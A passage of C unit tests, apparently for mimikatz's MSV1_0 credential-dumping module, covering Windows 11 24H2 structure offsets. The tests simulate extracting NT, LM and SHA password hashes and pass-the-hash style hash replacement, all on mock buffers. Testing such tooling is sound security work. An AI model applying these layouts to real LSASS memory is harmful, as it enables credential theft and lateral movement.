        "Build 10240 (Win10 1507) -> helper[1]"
    );

    /* Win10 1511 -> helper[2] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_10_1511) == &msv1_0_primaryHelper[2],
        "Build 10586 (Win10 1511) -> helper[2]"
    );

    /* Win10 1607 -> helper[3] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_10_1607) == &msv1_0_primaryHelper[3],
        "Build 14393 (Win10 1607) -> helper[3]"
    );

    /* Win11 22H2 (pre-24H2) -> still helper[3] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_11_22H2) == &msv1_0_primaryHelper[3],
        "Build 22621 (Win11 22H2) -> helper[3]"
    );

    /* Build just below 24H2 -> helper[3] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_11_24H2 - 1) == &msv1_0_primaryHelper[3],
        "Build 26099 (one below 24H2) -> helper[3]"
    );

    /* Win11 24H2 exactly -> helper[4] (the new 26100 helper) */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_11_24H2) == &msv1_0_primaryHelper[4],
        "Build 26100 (Win11 24H2) -> helper[4] (26100)"
    );

    /* Above 24H2 -> still helper[4] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_11_24H2 + 1000) == &msv1_0_primaryHelper[4],
        "Build 27100 (future) -> helper[4]"
    );
}

/* ================================================================== */
/*  TEST 5: KIWI_MSV1_0_LIST_64 layout (new 24H2 session list)        */
/* ================================================================== */

static void test_list_64_layout(void)
{
    printf("\n=== TEST: KIWI_MSV1_0_LIST_64 layout ===\n");

    /* LIST_64 is bigger than LIST_63 (two extra pointers) */
    TEST_ASSERT(
        sizeof(KIWI_MSV1_0_LIST_64) > sizeof(KIWI_MSV1_0_LIST_63),
        "LIST_64 is larger than LIST_63"
    );
    TEST_ASSERT(
        sizeof(KIWI_MSV1_0_LIST_64) == sizeof(KIWI_MSV1_0_LIST_63) + 2 * sizeof(PVOID),
        "LIST_64 is exactly 2 pointers larger than LIST_63"
    );

    /* The new unk_24h2_0/1 fields sit between waza and UserName */
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, unk_24h2_0) >
        offsetof(KIWI_MSV1_0_LIST_64, waza),
        "unk_24h2_0 comes after waza[]"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, unk_24h2_1) >
        offsetof(KIWI_MSV1_0_LIST_64, unk_24h2_0),
        "unk_24h2_1 comes after unk_24h2_0"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, UserName) >
        offsetof(KIWI_MSV1_0_LIST_64, unk_24h2_1),
        "UserName comes after unk_24h2_1"
    );

    /* Shared fields before the insertion point remain identical */
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, LocallyUniqueIdentifier) ==
        offsetof(KIWI_MSV1_0_LIST_63, LocallyUniqueIdentifier),
        "LocallyUniqueIdentifier offset unchanged from LIST_63"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, SecondaryLocallyUniqueIdentifier) ==
        offsetof(KIWI_MSV1_0_LIST_63, SecondaryLocallyUniqueIdentifier),
        "SecondaryLocallyUniqueIdentifier offset unchanged from LIST_63"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, waza) ==
        offsetof(KIWI_MSV1_0_LIST_63, waza),
        "waza offset unchanged from LIST_63"
    );

    /* Fields after the insertion are shifted by 2*sizeof(PVOID) */
    size_t shift = 2 * sizeof(PVOID);
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, UserName) ==
        offsetof(KIWI_MSV1_0_LIST_63, UserName) + shift,
        "UserName shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, Credentials) ==
        offsetof(KIWI_MSV1_0_LIST_63, Credentials) + shift,
        "Credentials shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, CredentialManager) ==
        offsetof(KIWI_MSV1_0_LIST_63, CredentialManager) + shift,
        "CredentialManager shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, pSid) ==
        offsetof(KIWI_MSV1_0_LIST_63, pSid) + shift,
        "pSid shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, LogonType) ==
        offsetof(KIWI_MSV1_0_LIST_63, LogonType) + shift,
        "LogonType shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, Session) ==
        offsetof(KIWI_MSV1_0_LIST_63, Session) + shift,
        "Session shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, LogonTime) ==
        offsetof(KIWI_MSV1_0_LIST_63, LogonTime) + shift,
        "LogonTime shifted by 2 pointers in LIST_64"
    );
    TEST_ASSERT(
        offsetof(KIWI_MSV1_0_LIST_64, LogonServer) ==
        offsetof(KIWI_MSV1_0_LIST_63, LogonServer) + shift,
        "LogonServer shifted by 2 pointers in LIST_64"
    );
}

/* ================================================================== */
/*  TEST 6: Enum helper for LIST_64 routes correctly by build number   */
/* ================================================================== */

static void test_enum_helper_selection(void)
{
    printf("\n=== TEST: Enum helper selection by build number ===\n");

    /* Pre-24H2 -> LIST_63 helper */
    const KUHL_M_SEKURLSA_ENUM_HELPER *h;

    h = mock_enum_helper(KULL_M_WIN_BUILD_11_22H2);
    TEST_ASSERT(
        h == &enumHelper_63,
        "Build 22621 (Win11 22H2) -> enumHelper_63"
    );
    TEST_ASSERT(
        h->tailleStruct == sizeof(KIWI_MSV1_0_LIST_63),
        "Pre-24H2 enum helper uses LIST_63 size"
    );

    h = mock_enum_helper(KULL_M_WIN_BUILD_11_24H2 - 1);
    TEST_ASSERT(
        h == &enumHelper_63,
        "Build 26099 -> enumHelper_63"
    );

    /* 24H2 exactly -> LIST_64 helper */
    h = mock_enum_helper(KULL_M_WIN_BUILD_11_24H2);
    TEST_ASSERT(
        h == &enumHelper_64,
        "Build 26100 (Win11 24H2) -> enumHelper_64"
    );
    TEST_ASSERT(
        h->tailleStruct == sizeof(KIWI_MSV1_0_LIST_64),
        "24H2 enum helper uses LIST_64 size"
    );

    /* Above 24H2 -> LIST_64 helper */
    h = mock_enum_helper(KULL_M_WIN_BUILD_11_24H2 + 500);
    TEST_ASSERT(
        h == &enumHelper_64,
        "Build 26600 (future) -> enumHelper_64"
    );
}

/* ================================================================== */
/*  TEST 7: Enum helper offsets correctly reference LIST_64 fields     */
/* ================================================================== */

static void test_enum_helper_64_offsets(void)
{
    printf("\n=== TEST: enumHelper_64 offsets match KIWI_MSV1_0_LIST_64 fields ===\n");

    TEST_ASSERT(
        enumHelper_64.offsetToLuid == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LocallyUniqueIdentifier),
        "offsetToLuid matches LIST_64.LocallyUniqueIdentifier"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToLogonType == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LogonType),
        "offsetToLogonType matches LIST_64.LogonType"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToSession == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, Session),
        "offsetToSession matches LIST_64.Session"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToUsername == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, UserName),
        "offsetToUsername matches LIST_64.UserName"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToDomain == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, Domaine),
        "offsetToDomain matches LIST_64.Domaine"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToCredentials == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, Credentials),
        "offsetToCredentials matches LIST_64.Credentials"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToPSid == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, pSid),
        "offsetToPSid matches LIST_64.pSid"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToCredentialManager == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, CredentialManager),
        "offsetToCredentialManager matches LIST_64.CredentialManager"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToLogonTime == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LogonTime),
        "offsetToLogonTime matches LIST_64.LogonTime"
    );
    TEST_ASSERT(
        enumHelper_64.offsetToLogonServer == (ULONG)offsetof(KIWI_MSV1_0_LIST_64, LogonServer),
        "offsetToLogonServer matches LIST_64.LogonServer"
    );
}

/* ================================================================== */
/*  TEST 8: Simulated credential extraction from a 26100 blob          */
/* ================================================================== */

static void test_credential_extraction_26100(void)
{
    printf("\n=== TEST: Simulated credential extraction from 26100 blob ===\n");

    /* Build a fake MSV1_0_PRIMARY_CREDENTIAL_26100 in a byte buffer */
    MSV1_0_PRIMARY_CREDENTIAL_26100 cred;
    memset(&cred, 0, sizeof(cred));

    /* Plant known test values */
    const BYTE testNtHash[LM_NTLM_HASH_LENGTH] = {
        0xDE, 0xAD, 0xBE, 0xEF, 0x01, 0x02, 0x03, 0x04,
        0x05, 0x06, 0x07, 0x08, 0x09, 0x0A, 0x0B, 0x0C
    };
    const BYTE testLmHash[LM_NTLM_HASH_LENGTH] = {
        0xCA, 0xFE, 0xBA, 0xBE, 0x11, 0x22, 0x33, 0x44,
        0x55, 0x66, 0x77, 0x88, 0x99, 0xAA, 0xBB, 0xCC
    };
    const BYTE testShaHash[SHA_DIGEST_LENGTH] = {
        0xAA, 0xBB, 0xCC, 0xDD, 0xEE, 0xFF, 0x00, 0x11,
        0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88, 0x99,
        0xAA, 0xBB, 0xCC, 0xDD
    };

    cred.isIso = FALSE;
    cred.isNtOwfPassword = TRUE;
    cred.isLmOwfPassword = TRUE;
    cred.isShaOwPassword = TRUE;
    cred.unkD = 0;
    memcpy(cred.NtOwfPassword, testNtHash, LM_NTLM_HASH_LENGTH);
    memcpy(cred.LmOwfPassword, testLmHash, LM_NTLM_HASH_LENGTH);
    memcpy(cred.ShaOwPassword, testShaHash, SHA_DIGEST_LENGTH);

    /* Use helper[4] offsets to read fields from the raw buffer, exactly
       as the real code does with offset-based access */
    const MSV1_0_PRIMARY_HELPER *h = &msv1_0_primaryHelper[4];
    PBYTE raw = (PBYTE)&cred;

    /* Read boolean flags via offsets */
    BOOLEAN readIsIso = *(PBOOLEAN)(raw + h->offsetToisIso);
    BOOLEAN readIsNt  = *(PBOOLEAN)(raw + h->offsetToisNtOwfPassword);
    BOOLEAN readIsLm  = *(PBOOLEAN)(raw + h->offsetToisLmOwfPassword);
    BOOLEAN readIsSha = *(PBOOLEAN)(raw + h->offsetToisShaOwPassword);

    TEST_ASSERT(readIsIso == FALSE, "Extracted isIso == FALSE from 26100 blob");
    TEST_ASSERT(readIsNt  == TRUE,  "Extracted isNtOwfPassword == TRUE from 26100 blob");
    TEST_ASSERT(readIsLm  == TRUE,  "Extracted isLmOwfPassword == TRUE from 26100 blob");
    TEST_ASSERT(readIsSha == TRUE,  "Extracted isShaOwPassword == TRUE from 26100 blob");

    /* Read NT hash via offset */
    PBYTE readNtHash = raw + h->offsetToNtOwfPassword;
    TEST_ASSERT(
        memcmp(readNtHash, testNtHash, LM_NTLM_HASH_LENGTH) == 0,
        "NT hash extracted correctly from 26100 blob via helper offset"
    );

    /* Read LM hash via offset */
    PBYTE readLmHash = raw + h->offsetToLmOwfPassword;
    TEST_ASSERT(
        memcmp(readLmHash, testLmHash, LM_NTLM_HASH_LENGTH) == 0,
        "LM hash extracted correctly from 26100 blob via helper offset"
    );

    /* Read SHA hash via offset */
    PBYTE readShaHash = raw + h->offsetToShaOwPassword;
    TEST_ASSERT(
        memcmp(readShaHash, testShaHash, SHA_DIGEST_LENGTH) == 0,
        "SHA hash extracted correctly from 26100 blob via helper offset"
    );

    /* Read DPAPIProtected via offset */
    PBYTE readDPAPI = raw + h->offsetToDPAPIProtected;
    TEST_ASSERT(
        readDPAPI == (PBYTE)&cred.DPAPIProtected,
        "DPAPIProtected pointer matches via helper offset"
    );
}

/* ================================================================== */
/*  TEST 9: Simulated session data extraction from LIST_64 blob        */
/* ================================================================== */

static void test_session_data_extraction_list64(void)
{
    printf("\n=== TEST: Simulated session data extraction from LIST_64 ===\n");

    KIWI_MSV1_0_LIST_64 entry;
    memset(&entry, 0, sizeof(entry));

    /* Plant known test values */
    entry.LocallyUniqueIdentifier.LowPart  = 0x12345678;
    entry.LocallyUniqueIdentifier.HighPart  = 0;
    entry.LogonType = 2;  /* Interactive */
    entry.Session   = 1;

    /* Use enum helper offsets to read fields, as kuhl_m_sekurlsa_enum does */
    PBYTE raw = (PBYTE)&entry;

    PLUID luid = (PLUID)(raw + enumHelper_64.offsetToLuid);
    TEST_ASSERT(
        luid->LowPart == 0x12345678,
        "LUID.LowPart extracted correctly via enumHelper_64"
    );

    ULONG logonType = *(PULONG)(raw + enumHelper_64.offsetToLogonType);
    TEST_ASSERT(logonType == 2, "LogonType extracted correctly via enumHelper_64");

    ULONG session = *(PULONG)(raw + enumHelper_64.offsetToSession);
    TEST_ASSERT(session == 1, "Session extracted correctly via enumHelper_64");

    /* Verify Credentials pointer offset resolves correctly */
    PKIWI_MSV1_0_CREDENTIALS *pCreds = (PKIWI_MSV1_0_CREDENTIALS *)(raw + enumHelper_64.offsetToCredentials);
    TEST_ASSERT(
        (PBYTE)pCreds == (PBYTE)&entry.Credentials,
        "Credentials pointer at correct offset in LIST_64"
    );

    /* Verify pSid pointer offset */
    PSID *pSid = (PSID *)(raw + enumHelper_64.offsetToPSid);
    TEST_ASSERT(
        (PBYTE)pSid == (PBYTE)&entry.pSid,
        "pSid pointer at correct offset in LIST_64"
    );

    /* Verify CredentialManager pointer offset */
    PVOID *pCredMgr = (PVOID *)(raw + enumHelper_64.offsetToCredentialManager);
    TEST_ASSERT(
        (PBYTE)pCredMgr == (PBYTE)&entry.CredentialManager,
        "CredentialManager pointer at correct offset in LIST_64"
    );
}

/* ================================================================== */
/*  TEST 10: Build number constant value                               */
/* ================================================================== */

static void test_build_number_constant(void)
{
    printf("\n=== TEST: Build number constants ===\n");

    TEST_ASSERT(
        KULL_M_WIN_BUILD_11_24H2 == 26100,
        "KULL_M_WIN_BUILD_11_24H2 == 26100"
    );
    TEST_ASSERT(
        KULL_M_WIN_BUILD_11_24H2 > KULL_M_WIN_BUILD_11_22H2,
        "24H2 build > 22H2 build"
    );
    TEST_ASSERT(
        KULL_M_WIN_BUILD_11_24H2 > KULL_M_WIN_BUILD_2022,
        "24H2 build > Server 2022 build"
    );
    TEST_ASSERT(
        KULL_M_WIN_BUILD_11_24H2 > KULL_M_WIN_BUILD_10_1607,
        "24H2 build > 10 1607 build"
    );
}

/* ================================================================== */
/*  TEST 11: Verify the unkD field (isDPAPIProtected replacement) works */
/*           correctly with offset-based PTH zeroing logic             */
/* ================================================================== */

static void test_pth_zeroing_via_26100_helper(void)
{
    printf("\n=== TEST: PTH-style zeroing via 26100 helper offsets ===\n");

    MSV1_0_PRIMARY_CREDENTIAL_26100 cred;
    memset(&cred, 0xFF, sizeof(cred));

    cred.isNtOwfPassword = TRUE;
    cred.isLmOwfPassword = TRUE;
    cred.isShaOwPassword = TRUE;

    const MSV1_0_PRIMARY_HELPER *h = &msv1_0_primaryHelper[4];
    PBYTE raw = (PBYTE)&cred;

    /* Simulate PTH zeroing as done in kuhl_m_sekurlsa_msv_enum_cred_callback_pth:
       zero out LM, SHA, and check isIso / isDPAPIProtected handling */

    /* Zero isLmOwfPassword */
    *(PBOOLEAN)(raw + h->offsetToisLmOwfPassword) = FALSE;
    TEST_ASSERT(cred.isLmOwfPassword == FALSE, "isLmOwfPassword zeroed via offset");

    /* Zero isShaOwPassword */
    *(PBOOLEAN)(raw + h->offsetToisShaOwPassword) = FALSE;
    TEST_ASSERT(cred.isShaOwPassword == FALSE, "isShaOwPassword zeroed via offset");

    /* Zero LM hash */
    memset(raw + h->offsetToLmOwfPassword, 0, LM_NTLM_HASH_LENGTH);
    BYTE zeroHash[LM_NTLM_HASH_LENGTH] = {0};
    TEST_ASSERT(
        memcmp(cred.LmOwfPassword, zeroHash, LM_NTLM_HASH_LENGTH) == 0,
        "LM hash zeroed via offset"
    );

    /* Zero SHA hash */
    memset(raw + h->offsetToShaOwPassword, 0, SHA_DIGEST_LENGTH);
    BYTE zeroSha[SHA_DIGEST_LENGTH] = {0};
    TEST_ASSERT(
        memcmp(cred.ShaOwPassword, zeroSha, SHA_DIGEST_LENGTH) == 0,
        "SHA hash zeroed via offset"
    );

    /* Check isIso via offset */
    if (h->offsetToisIso) {
        *(PBOOLEAN)(raw + h->offsetToisIso) = FALSE;
        TEST_ASSERT(cred.isIso == FALSE, "isIso zeroed via offset");
    }

    /* For 26100, offsetToisDPAPIProtected points to unkD (a DWORD, not BOOLEAN).
       The PTH code checks if(helper->offsetToisDPAPIProtected) then zeros it.
       Verify the offset targets the correct field. */
    if (h->offsetToisDPAPIProtected) {
        /* In the real code this is treated as a BOOLEAN write;
           verify the write lands in the unkD field */
        *(PBOOLEAN)(raw + h->offsetToisDPAPIProtected) = FALSE;
        BYTE *unkDBytes = (BYTE *)&cred.unkD;
        TEST_ASSERT(
            unkDBytes[0] == FALSE,
            "Writing FALSE to offsetToisDPAPIProtected lands in unkD[0]"
        );
    }

    /* Write a new NT hash via offset */
    const BYTE newNtHash[LM_NTLM_HASH_LENGTH] = {
        0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08,
        0x09, 0x0A, 0x0B, 0x0C, 0x0D, 0x0E, 0x0F, 0x10
    };
    *(PBOOLEAN)(raw + h->offsetToisNtOwfPassword) = TRUE;
    memcpy(raw + h->offsetToNtOwfPassword, newNtHash, LM_NTLM_HASH_LENGTH);
    TEST_ASSERT(
        memcmp(cred.NtOwfPassword, newNtHash, LM_NTLM_HASH_LENGTH) == 0,
        "NT hash replaced via PTH-style offset write"
    );
    TEST_ASSERT(cred.isNtOwfPassword == TRUE, "isNtOwfPassword still TRUE after PTH write");
}

/* ================================================================== */
/*  TEST 12: Verify helper[3] (1607) is NOT used for 24H2             */
/* ================================================================== */

static void test_helper_3_not_used_for_24h2(void)
{
    printf("\n=== TEST: helper[3] (1607) is distinct from helper[4] (26100) ===\n");

    const MSV1_0_PRIMARY_HELPER *h3 = &msv1_0_primaryHelper[3];
    const MSV1_0_PRIMARY_HELPER *h4 = &msv1_0_primaryHelper[4];

    TEST_ASSERT(h3 != h4, "helper[3] and helper[4] are different entries");

    /* The key structural difference: offsetToisDPAPIProtected.
       In helper[3] it points to isDPAPIProtected (BOOLEAN).
       In helper[4] it points to unkD (DWORD). */
    TEST_ASSERT(
        h3->offsetToisDPAPIProtected == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_10_1607, isDPAPIProtected),
        "helper[3].offsetToisDPAPIProtected -> 1607.isDPAPIProtected"
    );
    TEST_ASSERT(
        h4->offsetToisDPAPIProtected == FIELD_OFFSET(MSV1_0_PRIMARY_CREDENTIAL_26100, unkD),
        "helper[4].offsetToisDPAPIProtected -> 26100.unkD"
    );

    /* Build 26100 must not select helper[3] */
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_11_24H2) != h3,
        "Build 26100 does NOT select helper[3]"
    );
    TEST_ASSERT(
        mock_msv_helper(KULL_M_WIN_BUILD_11_24H2) == h4,
        "Build 26100 selects helper[4]"
    );
}

/* ================================================================== */
/*  main                                                               */
/* ================================================================== */

int main(void)
{
    printf("=== Windows 11 24H2 Credential Extraction Unit Tests ===\n");
    printf("Testing structures and logic from:\n");
    printf("  - kuhl_m_sekurlsa_msv1_0.c (MSV helper table, selection)\n");
    printf("  - kuhl_m_sekurlsa_utils.h   (KIWI_MSV1_0_LIST_64)\n");
    printf("  - kuhl_m_sekurlsa_msv1_0.h  (MSV1_0_PRIMARY_CREDENTIAL_26100)\n\n");

    test_credential_26100_layout();
    test_26100_vs_1607_differences();
    test_helper_table_26100_offsets();
    test_msv_helper_selection();
    test_list_64_layout();
    test_enum_helper_selection();
    test_enum_helper_64_offsets();
    test_credential_extraction_26100();
    test_session_data_extraction_list64();
    test_build_number_constant();
    test_pth_zeroing_via_26100_helper();
    test_helper_3_not_used_for_24h2();

    printf("\n=== SUMMARY ===\n");
    printf("Tests run:    %d\n", tests_run);
    printf("Tests passed: %d\n", tests_passed);
    printf("Tests failed: %d\n", tests_failed);

    return tests_failed > 0 ? 1 : 0;
}
